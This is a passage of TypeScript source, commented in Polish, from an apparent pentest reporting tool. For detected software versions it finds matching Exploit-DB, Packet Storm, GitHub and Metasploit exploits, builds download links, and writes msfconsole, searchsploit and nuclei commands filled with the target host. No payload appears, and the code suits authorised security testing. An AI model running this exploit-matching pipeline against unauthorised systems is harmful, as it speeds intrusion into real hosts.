        addedProduct++;
      }
    }
    if (![...byUrl.values()].some(l => l.source.startsWith("Exploit-DB"))) {
      const edbDdgText = await edbDdgPromise;
      if (edbDdgText) {
        const seenDdg = new Set<string>();
        for (const m of edbDdgText.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
          let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
          const mm = decoded.match(/https:\/\/www\.exploit-db\.com\/exploits\/(\d+)/);
          if (!mm || seenDdg.has(mm[1])) continue;
          seenDdg.add(mm[1]);
          const title = (m[1] || "").trim();
          push({ source: /metasploit/i.test(title) ? "Exploit-DB (MSF, wersja)" : "Exploit-DB (wersja)", label: title.slice(0, 90) || `Exploit-DB #${mm[1]}`, url: `https://www.exploit-db.com/exploits/${mm[1]}`, note: `EDB-ID ${mm[1]} (via DDG) · szukano: ${tech.name} ${tech.version}`, versionMatch: textHasVersion(title, tech.version) });
          if (seenDdg.size >= 3) break;
        }
      }
    }
    if (![...byUrl.values()].some(l => l.source.startsWith("GitHub PoC"))) {
      const ghDdgText = await ghDdgPromise;
      if (ghDdgText) {
        const seenGh = new Set<string>();
        for (const m of ghDdgText.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
          let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
          const mm = decoded.match(/https:\/\/github\.com\/([^/]+)\/([^/]+)\/blob\/[^/]+\/(.+)$/);
          if (!mm) continue;
          const file = (mm[3].split("/").pop() || "").toLowerCase();
          if (!/(poc|exploit|payload|shellcode|rce|inject|bypass|shell)/.test(file)) continue;
          const win = ghDdgText.slice(m.index || 0, (m.index || 0) + 500).toLowerCase();
          if (!textHasVersion(win, tech.version)) continue;
          const direct = `https://github.com/${mm[1]}/${mm[2]}/blob/${decoded.split("/blob/")[1]}`;
          if (seenGh.has(direct)) continue;
          seenGh.add(direct);
          push({ source: "GitHub PoC (wersja, DDG)", label: `${mm[1]}/${mm[2]}/${mm[3].split("/").pop()}`, url: direct, note: `plik PoC z wyszukiwarki · ${tech.name} ${tech.version}`, versionMatch: true });
          if (seenGh.size >= 3) break;
        }
      }
    }
    if (![...byUrl.values()].some(l => l.source.startsWith("Packet Storm"))) {
      const psText = await psDdgPromise;
      if (psText) {
        const seenPs = new Set<string>();
        for (const m of psText.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
          let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
          const mm = decoded.match(/https:\/\/(?:packetstormsecurity\.com|packetstorm\.news)\/files\/(\d+)\/([^?#\s]*)/);
          if (!mm || seenPs.has(mm[1])) continue;
          seenPs.add(mm[1]);
          const title = (m[1] || "").trim();
          push({ source: "Packet Storm (wersja)", label: title.slice(0, 90) || `Packet Storm #${mm[1]}`, url: `https://packetstormsecurity.com/files/${mm[1]}/${mm[2] || ""}`, note: `plik #${mm[1]} (via DDG) · szukano: ${tech.name} ${tech.version}`, versionMatch: textHasVersion(title, tech.version) });
          if (seenPs.size >= 3) break;
        }
      }
    }
    if (![...byUrl.values()].some(l => l.source.startsWith("Metasploit"))) {
      const r7Text = await r7DdgPromise;
      if (r7Text) {
        const seenR7 = new Set<string>();
        for (const m of r7Text.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
          let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
          const mm = decoded.match(/https:\/\/www\.rapid7\.com(\/db\/modules\/(?:exploit|auxiliary)\/[^\s"'&?#]+)/);
          if (!mm) continue;
          const direct = `https://www.rapid7.com${mm[1].replace(/\/$/, "")}`;
          if (seenR7.has(direct)) continue;
          const win = r7Text.slice(m.index || 0, (m.index || 0) + 500).toLowerCase();
          if (!textHasVersion(win, tech.version)) continue;
          seenR7.add(direct);
          push({ source: "Metasploit (Rapid7 DB, wersja)", label: (m[1] || "").trim().slice(0, 70) || mm[1], url: direct, note: `moduł MSF (via DDG) · dopasowanie: ${tech.name} ${tech.version}`, versionMatch: true });
          if (seenR7.size >= 3) break;
        }
      }
    }
    if (![...byUrl.values()].some(l => l.source.startsWith("Metasploit"))) {
      // Bezpośrednia strona wyszukiwania Rapid7 DB (Jina) — gdy DDG nie zwrócił modułów; linkujemy tylko gdy strona wspomina wersję.
      const r7Direct = await r7DirectPromise;
      if (typeof r7Direct === "string" && r7Direct.length > 80) {
        const seenR7d = new Set<string>();
        const matches = [
          ...r7Direct.matchAll(/\[([^\]]{3,140})\]\((https:\/\/www\.rapid7\.com\/db\/modules\/(?:exploit|auxiliary)\/[^)\s]+)\)/g),
          ...r7Direct.matchAll(/(https:\/\/www\.rapid7\.com\/db\/modules\/(?:exploit|auxiliary)\/[^\s)\]"'<>]+)/g),
        ];
        for (const m of matches) {
          const url = (m[2] || m[1] || "").replace(/\/$/, "");
          const title = m[2] ? String(m[1] || "").trim() : url.split("/").pop() || "";
          if (!url || seenR7d.has(url) || !/rapid7\.com\/db\/modules\/(?:exploit|auxiliary)\//.test(url)) continue;
          const idx = typeof m.index === "number" ? m.index : 0;
          const win = r7Direct.slice(Math.max(0, idx - 200), idx + 400).toLowerCase();
          if (!textHasVersion(win, tech.version)) continue;
          seenR7d.add(url);
          push({ source: "Metasploit (Rapid7 DB, wersja)", label: title.slice(0, 80) || url.split("/").slice(-2).join("/"), url, note: `moduł MSF z Rapid7 DB · dopasowanie: ${tech.name} ${tech.version}`, versionMatch: true });
          if (seenR7d.size >= 3) break;
        }
      }
    }
    if (![...byUrl.values()].some(l => l.source.startsWith("Nuclei"))) {
      const nucText = await nucleiDdgPromise;
      if (nucText) {
        const seenNuc = new Set<string>();
        for (const m of nucText.matchAll(/\[([^\]]{3,140})\]\(https:\/\/duckduckgo\.com\/l\/\?uddg=([^&)\s]+)[^)]*\)/g)) {
          let decoded = ""; try { decoded = decodeURIComponent(m[2]); } catch { continue; }
          const mm = decoded.match(/^https:\/\/github\.com\/projectdiscovery\/nuclei-templates\/(?:blob|tree)\/[^/]+\/(.+?\.ya?ml)(?:[?#].*)?$/);
          if (!mm) continue;
          const pathLow = mm[1].toLowerCase();
          const nameHit = nameTokens.some(t => pathLow.includes(t)) || pathLow.includes(tech.name.toLowerCase().replace(/[^a-z0-9]+/g, "-"));
          if (!nameHit || /\/cves\//.test(pathLow) || seenNuc.has(mm[1])) continue;
          const win = nucText.slice(m.index || 0, (m.index || 0) + 400).toLowerCase();
          const direct = `https://github.com/projectdiscovery/nuclei-templates/blob/main/${mm[1]}`;
          seenNuc.add(mm[1]);
          push({ source: "Nuclei (szablon technologii)", label: mm[1].split("/").pop() || tech.name, url: direct, note: `szablon Nuclei (${mm[1]}): nuclei -u https://<cel> -t ${mm[1]} (detekcja/ekspozycja, nie exploit)${textHasVersion(win, tech.version) ? ` · wynik wspomina ${tech.version}` : ""}`, versionMatch: textHasVersion(win, tech.version) });
          if (seenNuc.size >= 3) break;
        }
      }
    }
    {
      // Sploitus dla pary aplikacja+wersja (przez Jina): wpisy, których tytuł zawiera wykrytą wersję i token nazwy produktu.
      const splText = await sploitusPromise;
      if (typeof splText === "string") {
        const seenSp = new Set<string>();
        const candsSp = [...splText.matchAll(/\[([^\]]{6,240})\]\((https:\/\/sploitus\.com\/exploit\?id=[^)\s]+)\)/g)]
          .map(m => ({ title: m[1].replace(/\s+/g, " ").trim(), url: m[2] }))
          .filter(c => !/at NVD|Authoritative description/i.test(c.title))
          .filter(c => {
            const tl = c.title.toLowerCase();
            const nameHit = nameTokens.some(t => tl.includes(t)) || tl.includes(tech.name.toLowerCase());
            const verHit = textHasVersion(tl, tech.version);
            return nameHit && verHit && /(poc|proof|exploit|rce|payload|shell|inject|bypass|deserial|upload|traversal|sqli|xss|ssrf|jndi|command)/i.test(tl);
          });
        for (const c of candsSp) {
          if (seenSp.size >= 2) break;
          if (seenSp.has(c.url)) continue;
          seenSp.add(c.url);
          push({ source: "Sploitus (wpis, wersja)", label: c.title.slice(0, 90), url: c.url, note: `wpis agregatora Sploitus · dopasowanie: ${tech.name} ${tech.version} — otwórz, aby zobaczyć źródło i payload`, versionMatch: true });
        }
      }
    }
    if (msfPaths.length && ![...byUrl.values()].some(l => l.source.startsWith("Metasploit"))) {
      // Zweryfikowane moduły Metasploit z drzewa rapid7/metasploit-framework: ścieżka musi zawierać nazwę produktu,
      // a treść modułu (albo jego dokumentacja .md) musi wspominać wykrytą wersję — dopiero wtedy linkujemy.
      const normName = tech.name.toLowerCase().replace(/[^a-z0-9]+/g, "");
      const toksM = nameTokens.filter(t => !["the", "and", "for", "with", "server", "http", "web", "service", "manager"].includes(t));
      const pathNorm = (p: string) => p.toLowerCase().replace(/[^a-z0-9]+/g, "");
      const candsM = uniq(msfPaths.filter(p => {
        const np = pathNorm(p);
        if (normName.length >= 4 && np.includes(normName)) return true;
        return toksM.length > 0 && toksM.every(t => p.toLowerCase().includes(t));
      })).sort((a, b) => {
        const sc = (p: string) => (p.startsWith("modules/exploits/") ? 5 : 0) + (p.toLowerCase().includes(versionLow.replace(/[^a-z0-9.]/g, "")) ? 4 : 0) + (pathNorm(p).includes(normName) ? 3 : 0);
        return sc(b) - sc(a);
      }).slice(0, 5);
      let addedMsf = 0;
      for (const path of candsM) {
        if (addedMsf >= 2) break;
        const rawMod = await getText(`https://raw.githubusercontent.com/rapid7/metasploit-framework/master/${path}`).catch(() => null);
        if (!rawMod) continue;
        const modLow = rawMod.toLowerCase();
        let confirmed = textHasVersion(rawMod, tech.version);
        if (!confirmed) {
          const docPath = path.replace(/^modules\/exploits\//, "documentation/modules/exploit/").replace(/^modules\/auxiliary\//, "documentation/modules/auxiliary/").replace(/\.rb$/, ".md");
          if (docPath !== path) {
            const docContent = await getText(`https://raw.githubusercontent.com/rapid7/metasploit-framework/master/${docPath}`).catch(() => null);
            confirmed = !!docContent && textHasVersion(docContent, tech.version);
          }
        }
        if (!confirmed) continue;
        const cveHit = (rawMod.match(/CVE-\d{4}-\d+/i) || [])[0]?.toUpperCase();
        push({ source: "Metasploit (GitHub, wersja)", label: path.split("/").pop()?.replace(/\.rb$/, "") || path, url: `https://github.com/rapid7/metasploit-framework/blob/master/${path}`, note: `moduł MSF (master) dopasowany do wersji ${tech.name} ${tech.version}${cveHit ? ` · ${cveHit}` : ""} — sprawdź: msfconsole → use ... ; set RHOSTS <cel> ; check`, versionMatch: true });
        addedMsf++;
      }
    }
    const rank = (src: string) => src.startsWith("Exploit-DB") ? 0 : src.startsWith("Metasploit") && !src.includes("kandydat") ? 1 : src.startsWith("Packet Storm") ? 2 : src.startsWith("GitHub PoC") ? 3 : src.startsWith("Nuclei") ? 4 : src.startsWith("Sploitus") ? 5 : 6;
    const links = [...byUrl.values()].sort((a, b) => rank(a.source) - rank(b.source) || Number(b.versionMatch || false) - Number(a.versionMatch || false)).slice(0, 12);
    versionExploitCache.set(cacheKey, links);
    facts.versionExploits![cacheKey] = links;
    return null;
  });
}
/** Numer CVE bez prefiksu (np. 2026-29169) — wymagany przez skladnie msfconsole `search cve:<rrrr-nnnn>` (nie `cve:cve-...`). */
function cveNumber(id: string): string { const m = String(id).match(/CVE-(\d{4}-\d+)/i); return m ? m[1] : id; }
/** Zweryfikowana ścieżka modułu MSF wyłącznie z realnego linku (GitHub blob lub Rapid7 DB) — bez zgadywania nazw modułów. */
function msfModuleFromUrl(url: string): string {
  const gh = url.match(/rapid7\/metasploit-framework\/blob\/[^/]+\/modules\/((?:exploits|auxiliary)\/.+)\.rb(?:[?#].*)?$/i);
  if (gh) return gh[1].replace(/^exploits\//, "exploit/");
  const r7 = url.match(/rapid7\.com\/db\/modules\/((?:exploit|auxiliary)\/[^\s"'&?#]+?)\/?$/i);
  if (r7) return r7[1];
  return "";
}
/** Komenda msfconsole dla linku do modułu MSF (GitHub blob / Rapid7 DB): poprawna skladnia `use exploit/...` (+ set RHOSTS <cel>).
 *  Gdy URL nie jest modułem, a znamy CVE, zwracamy wyłącznie bezpieczne wyszukiwanie `search cve:<rrrr-nnnn>` — bez wymyślonych modułów. */
function msfUseHint(url: string, target?: string, cveId?: string): string {
  const mod = msfModuleFromUrl(url);
  if (mod) {
    const action = mod.startsWith("exploit/") ? " ; check" : mod.startsWith("auxiliary/") ? " ; run" : "";
    return `msfconsole: use ${esc(mod)}${target ? ` ; set RHOSTS ${esc(target)}` : ""}${action}`;
  }
  if (cveId && /^CVE-\d{4}-\d+$/i.test(cveId)) return `msfconsole: search cve:${esc(cveNumber(cveId))} (wybierz moduł z wyniku, potem use <moduł> ; set RHOSTS ${esc(target || "<cel>")} ; check)`;
  return "";
}
/** Podpowiedzi MSF dla listy CVE: tylko moduły znalezione i potwierdzone w tej sesji (z linków weryfikowanych) albo bezpieczne `search cve:`.
 *  Nie zgadujemy ścieżek modułów — błędna nazwa modułu jest gorsza niż jej brak. */
function msfModuleHints(f: Facts, cveIds: string[]): string {
  const found: string[] = [];
  for (const rawId of uniq(cveIds.map(x => x.toUpperCase()))) {
    const links = f.exploitPoCs?.[rawId] || [];
    const modLinks = links.filter(l => msfModuleFromUrl(l.url) && !l.source.includes("kandydat"));
    if (modLinks.length) {
      for (const l of modLinks.slice(0, 2)) {
        const mod = msfModuleFromUrl(l.url);
        found.push(`• ${rawId}: use ${mod} ; set RHOSTS ${f.hostname || f.ip || "<cel>"} ; ${mod.startsWith("auxiliary/") ? "run" : "check"} (moduł zweryfikowany w pliku ${l.source})`);
      }
    } else if (links.some(l => l.source.startsWith("Metasploit (kandydat"))) {
      found.push(`• ${rawId}: brak potwierdzonego modułu — msfconsole: search cve:${cveNumber(rawId)} (kandydat po nazwie wymaga ręcznej weryfikacji)`);
    } else {
      found.push(`• ${rawId}: brak potwierdzonego modułu w drzewie MSF — msfconsole: search cve:${cveNumber(rawId)} ; searchsploit ${rawId}`);
    }
  }
  return found.length ? found.slice(0, 6).join("\n") : "brak zweryfikowanych modułów MSF dla tych CVE — sprawdź ręcznie: msfconsole → search cve:<rrrr-nnnn> oraz searchsploit <CVE>.";
}
/** Czy URL to bezpośrednio pobieralny exploit (strona exploitu EDB, plik Packet Storm, plik GitHub blob o nazwie typowej dla PoC/exploita lub z numerem CVE) — nie advisory/blog/dokumentacja/wyszukiwarka/korzeń repozytorium. */
function isDirectExploitRef(r: string): boolean {
  if (/exploit-db\.com\/exploits\/\d+/.test(r)) return true;
  if (/packetstorm(?:security\.com|\.news)\/files\/\d+\//.test(r)) return true;
  const gh = r.match(/github\.com\/[^/\s]+\/[^/\s]+\/blob\/[^/]+\/(.+)$/);
  if (!gh || /advisories|topics|search|issues|pulls|commit/.test(r)) return false;
  const rest = gh[1];
  const file = (rest.split("/").pop() || "").toLowerCase();
  return /(poc|exploit|payload|shellcode|rce|inject|bypass|shell)/.test(file) || /\d{4}[-_]\d{4,}/.test(rest);
}
/** Link do pobrania pliku exploita: GitHub blob -> raw.githubusercontent (bezpośrednie pobranie), Rapid7 DB -> plik modułu MSF w GitHub, inne URL bez zmian. */
function exploitDownloadHref(url: string): string {
  const edb = url.match(/exploit-db\.com\/exploits\/(\d+)/);
  if (edb) return `https://www.exploit-db.com/download/${edb[1]}`;
  const gh = url.match(/^https:\/\/github\.com\/([^/]+)\/([^/]+)\/blob\/([^/]+)\/(.+)$/);
  if (gh) return `https://raw.githubusercontent.com/${gh[1]}/${gh[2]}/${gh[3]}/${gh[4]}`;
  const r7 = url.match(/rapid7\.com\/db\/modules\/(exploit|auxiliary)\/([^\s"'&?#]+?)\/?$/);
  if (r7) {
    const modPath = `modules/${r7[1] === "exploit" ? "exploits" : "auxiliary"}/${r7[2].replace(/\.rb$/, "")}.rb`;
    return `https://github.com/rapid7/metasploit-framework/blob/master/${modPath}`;
  }
  return url;
}
/** Czy URL prowadzi wprost do pobrania exploita lub strony exploita (EDB/Packet Storm/plik GitHub/moduł MSF) — bez dokumentacji, advisories i korzeni repozytoriów. */
function isDownloadableExploitUrl(url: string): boolean {
  return /exploit-db\.com\/exploits\/\d+/.test(url) || /packetstorm(?:security\.com|\.news)\/files\/\d+\//.test(url) || /github\.com\/[^/\s]+\/[^/\s]+\/(?:blob|tree)\//.test(url) || /raw\.githubusercontent\.com\//.test(url) || /rapid7\.com\/db\/modules\/(?:exploit|auxiliary)\//.test(url);
}
/** Linki do wyszukiwarek gotowych exploitów/payloadów dla konkretnej aplikacji i wersji (gdy brak zweryfikowanego PoC).
 *  To celowo wyszukiwania (nie strony exploitów), więc nie trafiają do puli zweryfikowanych PoC. */
type ExploitSearchLink = { source: string; label: string; url: string; note?: string };
function exploitSearchLinksFor(name: string, version?: string): ExploitSearchLink[] {
  const product = String(name || "").trim();
  if (!product) return [];
  const q = [product, version].filter(Boolean).join(" ").trim();
  const enc = encodeURIComponent(q);
  const links: ExploitSearchLink[] = [
    { source: "Exploit-DB", label: `Exploit-DB: ${q}`, url: `https://www.exploit-db.com/search?q=${enc}`, note: "wyszukiwanie wpisów Exploit-DB po nazwie i wersji (każdy wpis ma przycisk pobrania /download)" },
    { source: "Sploitus", label: `Sploitus: ${q}`, url: `https://sploitus.com/?query=${enc}`, note: "agregator exploitów i PoC (Exploit-DB, GitHub, Packet Storm, MSF)" },
    { source: "Packet Storm", label: `Packet Storm: ${q}`, url: `https://packetstormsecurity.com/search/?q=${enc}`, note: "pliki exploitów i advisory Packet Storm" },
    { source: "Rapid7/Metasploit", label: `Rapid7: ${q}`, url: `https://www.rapid7.com/db/?q=${enc}&type=metasploit`, note: "moduły Metasploit dla produktu/wersji (use/set RHOSTS/check)" },
    { source: "GitHub PoC", label: `GitHub PoC: ${q}`, url: `https://github.com/search?q=${enc}+exploit&type=repositories`, note: "repozytoria PoC (sprawdź kod i wersję, nie tylko nazwę)" },
    { source: "GitHub kod", label: `GitHub code: ${q}`, url: `https://github.com/search?q=${encodeURIComponent(`"${q}" exploit OR poc OR payload`)}&type=code`, note: "pliki kodu z payloadem/exploitem w treści repozytoriów" },
    { source: "Vulners", label: `Vulners: ${q}`, url: `https://vulners.com/search?query=${enc}`, note: "baza podatności i exploitów (w tym PoC z wielu źródeł)" },
    { source: "VulDB", label: `VulDB: ${q}`, url: `https://vuldb.com/?search=${enc}`, note: "baza podatności z referencjami do exploitów i PoC" },
    { source: "CVEDetails", label: `CVEDetails: ${q}`, url: `https://www.cvedetails.com/google-search-results.php?q=${enc}`, note: "CVE produktu/wersji z linkami do exploitów" },
    { source: "NVD", label: `NVD: ${q}`, url: `https://nvd.nist.gov/vuln/search/results?query=${enc}&search_type=all`, note: "CVE po słowach kluczowych produktu/wersji" },
    { source: "Nuclei", label: `Nuclei templates: ${q}`, url: `https://github.com/search?q=${encodeURIComponent(`repo:projectdiscovery/nuclei-templates "${q}"`)}&type=code`, note: "szablony detekcji Nuclei — uruchom: nuclei -u <URL> -t <plik>" },
    { source: "GitHub MSF", label: `GitHub MSF: ${q}`, url: `https://github.com/search?q=${encodeURIComponent(`repo:rapid7/metasploit-framework "${q}"`)}&type=code`, note: "moduły Metasploit w repozytorium (sprawdź wersję w pliku modułu)" },
    { source: "Exploit-DB CVE", label: `Exploit-DB (CVE): ${q}`, url: `https://www.exploit-db.com/search?q=${enc}&cve=`, note: "wyszukiwanie Exploit-DB po nazwie produktu — link nie ustawia filtra CVE; dopisz numer CVE w polu „CVE” na stronie wyników" },
  ];
  if (/wordpress|woocommerce|wp-|plugin|theme/i.test(product)) links.push({ source: "WPScan", label: `WPScan: ${product}`, url: `https://wpscan.com/search?text=${enc}`, note: "CVE dla wtyczek/motywów WordPress" });
  if (/drupal|joomla|magento|prestashop/i.test(product)) links.push({ source: "Patchstack/CVE", label: `CVE Search: ${q}`, url: `https://www.cve.org/CVERecord/SearchResults?query=${enc}`, note: "oficjalne rekordy CVE (CVE.org) dla produktu/wersji" });
  return links;
}
/** Krótka lista linków-wyszukiwarek dla CVE (zapas, gdy w danym biegu nie znaleziono zweryfikowanego PoC). */
function cveSearchLinksHtml(id: string): string {
  const enc = encodeURIComponent(id);
  const links: Array<[string, string]> = [
    ["Exploit-DB", `https://www.exploit-db.com/search?cve=${enc}`],
    ["Sploitus", `https://sploitus.com/?query=${enc}`],
    ["GitHub PoC", `https://github.com/search?q=${enc}+exploit&type=repositories`],
    ["GitHub kod", `https://github.com/search?q=${encodeURIComponent(`${id} exploit OR poc OR payload`)}&type=code`],
    ["Packet Storm", `https://packetstormsecurity.com/search/?q=${enc}`],
    ["Rapid7/Metasploit", `https://www.rapid7.com/db/?q=${enc}&type=metasploit`],
    ["Vulners", `https://vulners.com/search?query=${enc}`],
    ["VulDB", `https://vuldb.com/?search=${enc}`],
    ["CVEDetails", `https://www.cvedetails.com/cve/${enc}/`],
    ["NVD", `https://nvd.nist.gov/vuln/detail/${enc}`],
    ["Nuclei templates", `https://github.com/search?q=${encodeURIComponent(`repo:projectdiscovery/nuclei-templates ${id}`)}&type=code`],
    ["GitHub MSF", `https://github.com/search?q=${encodeURIComponent(`repo:rapid7/metasploit-framework ${id}`)}&type=code`],
    ["PoC-in-GitHub", `https://github.com/search?q=${encodeURIComponent(`repo:nomi-sec/PoC-in-GitHub ${id}`)}&type=code`],
    ["trickest/cve", `https://github.com/search?q=${encodeURIComponent(`repo:trickest/cve ${id}`)}&type=code`],
  ];
  return links.map(([label, url]) => linkHtml(url, label)).join(" · ")
    + ` · offline: <code>searchsploit ${esc(id)}</code> · <code>msfconsole -q -x "search cve:${esc(cveNumber(id))}"</code> · <code>nuclei -u &lt;URL&gt; -id ${esc(id)}</code>`;
}
/** CVE przypisane do wykrytej technologii/wersji na podstawie CPE i opisów CVE (do linkowania exploitów per aplikacja). */
function techCveIds(f: Facts, tech: Tech): string[] {
  const nameTokens = tech.name.toLowerCase().split(/[^a-z0-9]+/).filter(w => w.length >= 3);
  if (!nameTokens.length) return [];
  const ids = new Set<string>();
  for (const [cpe, cves] of Object.entries(f.cpeCves || {})) {
    const p = parseCpe(cpe);
    if (!p) continue;
    const prod = p.product.replace(/_/g, " ");
    const prodHit = nameTokens.some(t => prod.includes(t) || t.includes(p.product)) || tech.name.toLowerCase().includes(p.product);
    const verHit = !p.version || !tech.version || p.version === tech.version || String(tech.version).startsWith(p.version) || p.version.startsWith(String(tech.version));
    if (prodHit && verHit) for (const cve of cves) if (/^CVE-\d{4}-\d+$/i.test(cve)) ids.add(cve.toUpperCase());
  }
  for (const c of f.cveDetails || []) {
    const text = `${c.title || ""} ${c.description || ""}`;
    const nameHit = textHasNameToken(text, tech.name);
    const verHit = !tech.version || textHasVersion(text, tech.version);
    if (nameHit && verHit) ids.add(c.id.toUpperCase());
  }
  return [...ids];
}
/** HTML: gotowe exploity + wyszukiwarki payloadów dla każdej wykrytej wersji aplikacji. */
function appVersionExploitHtml(f: Facts, limit = 12): string {
  const techs = uniq((f.technologies || []).filter(t => t.name && t.version).map(t => `${t.name}\u0000${t.version}\u0000${t.category || ""}`))
    .map(key => { const [name, version, category] = key.split("\u0000"); return { name, version, category, source: "fingerprint" } as Tech; });
  const cpeTechs: Tech[] = [];
  for (const cpe of f.cpes || []) {
    const p = parseCpe(cpe);
    if (p?.version) cpeTechs.push({ name: p.product.replace(/_/g, " "), version: p.version, source: "CPE" });
  }
  const all = uniq([...techs, ...cpeTechs].map(t => `${t.name}\u0000${t.version}`)).map(key => {
    const [name, version] = key.split("\u0000");
    const found = [...techs, ...cpeTechs].find(t => t.name === name && t.version === version)!;
    return found;
  }).slice(0, limit);
  if (!all.length) return "";
  const lines = all.map(t => {
    const ids = techCveIds(f, t);
    const verified: string[] = [];
    const seenVerified = new Set<string>();
    const versionKey = `${t.name} ${t.version}`.toLowerCase();
    for (const l of f.versionExploits?.[versionKey] || []) {
      if (seenVerified.has(l.url) || verified.length >= 5) continue;
      seenVerified.add(l.url);
      verified.push(`${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)}${l.note ? ` <span class="muted">(${esc(l.source)} · ${esc(l.note)})</span>` : ` <span class="muted">(${esc(l.source)})</span>`}${msfUseHint(l.url, f.hostname || f.ip)}`);
    }
    for (const id of ids) for (const l of f.exploitPoCs?.[id] || []) {
      const key = `${id}|${l.url}`;
      if (seenVerified.has(key) || seenVerified.has(l.url) || verified.length >= 6) continue;
      seenVerified.add(key); seenVerified.add(l.url);
      verified.push(`${esc(id)}: ${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)} <span class="muted">(${esc(l.source)})</span>${msfUseHint(l.url, f.hostname || f.ip, id)}`);
    }
    const search = exploitSearchLinksFor(t.name, t.version).slice(0, 6).map(l => linkHtml(l.url, l.source)).join(" · ");
    const offline = `<code>searchsploit ${esc(t.name)} ${esc(t.version)}</code>${ids.length ? ` · <code>searchsploit ${esc(ids[0])}</code>` : ""} · <code>msfconsole -q -x "search ${esc(t.name.toLowerCase().split(/[^a-z0-9]+/)[0] || t.name)}"</code>`;
    return `<b>${esc(t.name)} ${esc(t.version)}</b>${ids.length ? ` — CVE: ${ids.slice(0, 6).map(id => esc(id)).join(", ")}` : ""}\n   ${verified.length ? `✅ pobierz gotowe exploity/PoC dopasowane do wersji: ${verified.join(" · ")}\n   ` : ""}🔎 szukaj payloadów: ${search}\n   ⌨️ offline / lokalnie: ${offline}`;
  });
  return lines.join("\n");
}
/** Dla konkretnego CVE: wykryte aplikacje/wersje dopasowane przez CPE/opis + gotowe exploity dla TEJ wersji (pobrania) i wyszukiwarki. */
function cveMatchedAppsHtml(f: Facts, cveId: string): string {
  const id = cveId.toUpperCase();
  const techs: Tech[] = [];
  const seen = new Set<string>();
  const addT = (t: Tech) => {
    if (!t.name || !t.version) return;
    const k = `${t.name} ${t.version}`.toLowerCase();
    if (seen.has(k)) return;
    seen.add(k); techs.push(t);
  };
  for (const t of f.technologies || []) addT(t);
  for (const cpe of f.cpes || []) { const p = parseCpe(cpe); if (p?.version) addT({ name: p.product.replace(/_/g, " "), version: p.version, source: "CPE" }); }
  const matched = techs.filter(t => techCveIds(f, t).includes(id)).slice(0, 4);
  if (!matched.length) return "";
  return matched.map(t => {
    const key = `${t.name} ${t.version}`.toLowerCase();
    const links: string[] = [];
    const seenUrl = new Set<string>();
    const addLink = (l: ExploitLink, label?: string) => {
      if (links.length >= 6 || seenUrl.has(l.url)) return;
      seenUrl.add(l.url);
      links.push(`${label ? `${esc(label)}: ` : ""}${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)} <span class="muted">(${esc(l.source)}${l.versionMatch ? " · 🎯 wersja" : ""})</span>${msfUseHint(l.url, f.hostname || f.ip, id)}`);
    };
    for (const l of f.exploitPoCs?.[id] || []) addLink(l, id);
    for (const l of f.versionExploits?.[key] || []) addLink(l);
    const search = exploitSearchLinksFor(t.name, t.version).slice(0, 5).map(l => linkHtml(l.url, l.source)).join(" · ");
    const offline = `<code>searchsploit ${esc(t.name)} ${esc(t.version)}</code> · <code>searchsploit ${esc(id)}</code>`;
    return `dopasowana aplikacja: <b>${esc(t.name)} ${esc(t.version)}</b>${links.length ? ` — ✅ exploity / PoC do pobrania: ${links.join(" · ")}` : " — brak zweryfikowanego bezpośredniego PoC dla tej wersji w tej sesji"} · 🔎 ${search} · ⌨️ ${offline}`;
  }).join("\n  ");
}
/** Macierz „aplikacja/wersja → CVE → bezpośrednie pobrania exploita → wyszukiwarki → msfconsole”.
 *  Jedno miejsce, w którym pentester widzi całą ścieżkę od fingerprintu do gotowego payloadu (HTML). */
function exploitMatrixHtml(f: Facts, limit = 12): string {
  const techs: Tech[] = [];
  const seen = new Set<string>();
  const pushTech = (t: Tech) => {
    if (!t.name || !t.version) return;
    const key = `${t.name} ${t.version}`.toLowerCase();
    if (seen.has(key)) return;
    seen.add(key);
    techs.push(t);
  };
  for (const t of f.technologies || []) pushTech(t);
  for (const cpe of f.cpes || []) {
    const p = parseCpe(cpe);
    if (p?.version) pushTech({ name: p.product.replace(/_/g, " "), version: p.version, category: "CPE", source: "CPE" });
  }
  if (!techs.length) return "";
  const metaOf = (id: string) => (f.cveDetails || []).find(c => c.id.toUpperCase() === id.toUpperCase());
  const scored = techs.map(t => {
    const ids = techCveIds(f, t).sort((a, b) => {
      const ma = metaOf(a), mb = metaOf(b);
      return ((mb?.kev ? 1 : 0) - (ma?.kev ? 1 : 0)) || ((mb?.cvss || 0) - (ma?.cvss || 0)) || ((mb?.epss || 0) - (ma?.epss || 0));
    });
    const key = `${t.name} ${t.version}`.toLowerCase();
    const verLinks = f.versionExploits?.[key] || [];
    const eol = (f.eolStatus || []).find(e => e.name.toLowerCase() === t.name.toLowerCase() && e.version === t.version);
    const cvePocCount = ids.reduce((n, id) => n + (f.exploitPoCs?.[id]?.length || 0), 0);
    const score = (eol && !eol.supported ? 40 : 0) + (metaOf(ids[0] || "")?.kev ? 30 : 0) + Math.min(20, ids.length * 3) + Math.min(25, verLinks.length * 8) + Math.min(15, cvePocCount * 5);
    return { t, ids, verLinks, eol, score };
  }).sort((a, b) => b.score - a.score || a.t.name.localeCompare(b.t.name)).slice(0, limit);
  const lines = scored.map(({ t, ids, verLinks, eol }) => {
    const key = `${t.name} ${t.version}`.toLowerCase();
    const host = f.hostname || f.ip || "<cel>";
    const downloads: string[] = [];
    const seenUrl = new Set<string>();
    const addLink = (l: ExploitLink, prefix = "", cveId?: string) => {
      if (downloads.length >= 6 || seenUrl.has(l.url)) return;
      seenUrl.add(l.url);
      downloads.push(`${prefix}${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)} <span class="muted">(${esc(l.source)})</span>${msfUseHint(l.url, host, cveId)}`);
